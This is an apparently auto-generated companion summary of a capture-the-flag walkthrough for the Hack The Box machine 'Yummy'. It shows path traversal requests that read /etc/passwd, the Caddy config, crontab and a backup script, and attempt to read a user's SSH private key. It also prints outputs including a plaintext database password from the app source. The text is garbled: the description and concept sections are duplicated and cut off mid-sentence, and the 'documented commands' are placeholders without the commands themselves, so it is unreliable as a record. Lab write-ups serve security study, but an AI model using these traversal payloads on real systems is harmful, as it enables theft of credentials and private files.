# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F38E35A35F70837E`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Hard/Yummy/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Hard/Yummy/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `scripting`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon port scan 22/tcp ssh 80/tcp http Caddy httpd From the top-bar of the index page, we can find the login page, register page and dashboard page.And when we make a test account and check the dashboard, there is nothing there. We can use handle the download link http://yummy.htb/reminder/21 by using burpsuite. We find there is a call for GET /export/Yummy_reservation_20241026_130347.ics HTTP/1.1 that would be a Path traversal vulner. the payload would GET /export/../../../../../../etc/passwd HTTP/1.1 So I would want to check id_rsa of user qa , the payload would be GET /export/../../../../../../home/qa/.ssh/id_rsa HTTP/1.1 But # Not Found there. GET /export/../../../../../../etc/caddy/Caddyfile HTTP/1.1 GET /export/../../../../../../etc/crontab HTTP/1.1 GET /export/../../../../../../data/scripts/app_backup.sh So we need to continue fuzz and enumerate the valid file path GET /export/.

## Concept

1,Recon port scan 22/tcp ssh 80/tcp http Caddy httpd From the top-bar of the index page, we can find the login page, register page and dashboard page.And when we make a test account and check the dashboard, there is nothing there. We can use handle the download link http://yummy.htb/reminder/21 by using burpsuite. We find there is a call for GET /export/Yummy_reservation_20241026_130347.ics HTTP/1.1 that would be a Path traversal vulner. the payload would GET /export/../../../../../../etc/passwd HTTP/1.1 So I would want to check id_rsa of user qa , the payload would be GET /export/../../../../../../home/qa/.ssh/id_rsa HTTP/1.1 But # Not Found there. GET /export/../../../../../../etc/caddy/Caddyfile HTTP/1.1 GET /export/../../../../../../etc/crontab HTTP/1.1 GET /export/../../../../../../data/scripts/app_backup.sh So we need to continue fuzz and enumerate the valid file path GET /export/.

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

burpsuite, sqlmap, curl, netcat, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
dev:x:1000:1000:dev:/home/dev:/bin/bash
mysql:x:110:110:MySQL Server,,,:/nonexistent:/bin/false
caddy:x:999:988:Caddy web server:/var/lib/caddy:/usr/sbin/nologin
postfix:x:111:112::/var/spool/postfix:/usr/sbin/nologin
qa:x:1001:1001::/home/qa:/bin/bash

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
:80 {
    @ip {
        header_regexp Host ^(\d{1,3}\.){3}\d{1,3}$
    }
    redir @ip http://yummy.<REDACTED_FLAG>
    reverse_proxy 127.0.0.1:3000 {
    header_down -Server  
    }
}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
# You can also override PATH, but by default, newer versions inherit it from the environment
#PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name command to be executed
17 *	* * *	root	cd / && run-parts --report /etc/cron.hourly
25 6	* * *	root	test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6	* * 7	root	test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6	1 * *	root	test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
#
*/1 * * * * www-data /bin/bash /data/scripts/app_backup.sh
*/15 * * * * mysql /bin/bash /data/scripts/table_cleanup.sh
* * * * * mysql /bin/bash /data/scripts/dbmonitor.sh
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
#!/bin/bash

cd /var/www
/usr/bin/rm backupapp.zip
/usr/bin/zip -r backupapp.zip /opt/app

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
/opt/app/app.py
db_config = {
    'host': '127.0.0.1',
    'user': 'chef',
    'password': '3wDo7gSRZIwIHRxZ!',
    'database': 'yummy_db',
    'cursorclass': pymysql.cursors.DictCursor,
    'client_flag': CLIENT.MULTI_STATEMENTS

}
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```text
@app.route('/admindashboard', methods=['GET', 'POST'])
def admindashboard():
        validation = validate_login()
        if validation != "administrator":
            return redirect(url_for('login'))
```

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Hard/Yummy/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Hard/Yummy/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
